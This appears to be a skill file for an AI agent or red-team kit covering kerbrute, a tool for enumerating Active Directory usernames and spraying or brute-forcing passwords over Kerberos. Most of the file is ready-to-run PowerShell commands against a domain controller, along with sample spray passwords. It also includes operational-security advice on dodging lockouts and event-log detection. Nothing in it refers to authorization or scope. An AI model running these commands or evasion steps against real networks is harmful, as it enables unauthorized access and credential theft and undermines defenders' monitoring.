---
name: "kerbrute-enum"
description: "Enumerate valid Active Directory users and spray passwords using Kerberos pre-authentication without triggering lockouts."
tags: ["red-team", "active-directory", "recon", "credential-access"]
---
# kerbrute-enum
Fast Kerberos-based username enumeration and password spraying tool — uses Kerberos pre-auth to validate usernames and spray passwords without generating traditional logon failure events.

## When to use
- "Enumerate AD users" / "password spray" / "find valid usernames" / "Kerberos enum"
- Username enumeration against AD when you have network access to DC
- Password spraying with minimal lockout risk (one password per user per spray)
- Initial access phase — before you have valid credentials
- Stealthier alternative to LDAP enumeration

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\kerbrute\kerbrute_windows_amd64.exe`
- Requires network access to domain controller (port 88/TCP Kerberos)
- No domain credentials required for username enum
- ⚠️ Username enum does NOT generate Event 4625 (failed logon) — very stealthy
- ⚠️ Password spray DOES generate Kerberos pre-auth failures — monitor lockout policy first
- Username wordlist needed for enum/spray

## Core commands

```powershell
# Set path
$kb = "D:\GoBag\09_SOFTWARE\Security_Tools\kerbrute\kerbrute_windows_amd64.exe"

# --- USER ENUMERATION ---

# Enumerate valid users from wordlist
& $kb userenum --dc DC_IP -d corp.local C:\temp\users.txt

# Enumerate with verbose output
& $kb userenum --dc DC_IP -d corp.local C:\temp\users.txt -v

# Output valid users to file
& $kb userenum --dc DC_IP -d corp.local C:\temp\users.txt -o C:\temp\valid_users.txt

# Use threads for faster enumeration
& $kb userenum --dc DC_IP -d corp.local C:\temp\users.txt -t 50

# --- PASSWORD SPRAY ---

# Spray a single password against user list (SAFE — one password per user)
& $kb passwordspray --dc DC_IP -d corp.local C:\temp\valid_users.txt 'Winter2024!'

# Spray with output
& $kb passwordspray --dc DC_IP -d corp.local C:\temp\valid_users.txt 'Password123' -o C:\temp\spray_results.txt

# --- BRUTE FORCE (single user, password list) ---

# Brute force a specific account
& $kb bruteuser --dc DC_IP -d corp.local C:\temp\passwords.txt targetuser

# Brute force all users (DANGEROUS — may cause lockouts)
& $kb bruteforce --dc DC_IP -d corp.local C:\temp\combo_list.txt

# --- USERNAME WORDLISTS (generate from OSINT) ---
# Build from theHarvester output, LinkedIn, etc.
# Common patterns: firstname.lastname, flastname, firstnamel, etc.
# Good wordlist: https://github.com/insidetrust/statistically-likely-usernames

# Auto-generate username list from names (using namemash.py or similar)
# Then feed to kerbrute

# --- USEFUL FLAGS ---
# --dc            Domain controller IP/hostname
# -d              Domain name (e.g., corp.local)
# -t              Threads (default: 10)
# -o              Output file for successful finds
# --downgrade     Force RC4 (may help with newer DCs)
# --safe          Abort spray if >= 10 consecutive failures (prevent lockout)
# -v              Verbose output

# --- SPRAY TIMING (avoid lockouts) ---
# Check domain lockout policy FIRST:
# net accounts /domain
# Standard: 5 attempts, 30 min window
# Safe spray: 1 password per user, wait > lockout window between rounds
& $kb passwordspray --dc DC_IP -d corp.local C:\temp\users.txt 'Spring2024!' --safe
# Wait 30+ minutes before next spray round
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\kerbrute\`

## OPSEC notes
- Username enumeration via Kerberos DOES NOT appear in standard Event 4625 logs
- However, Kerberos AS-REQ traffic for invalid users generates Event 4768 with error code 0x6
- Password spray failures generate Event 4771 on DC — monitor threshold
- Use `--safe` flag to auto-stop if many consecutive failures detected
- Always check lockout policy before spraying
- Spread spray over time — one password per day is safer than batch
- DC IP in Kerberos traffic reveals your position to network monitoring

## Keychain keys needed
- None

## Related skills
- bloodhound-ad
- rubeus-kerberos
- impacket-suite
- hashcat-crack
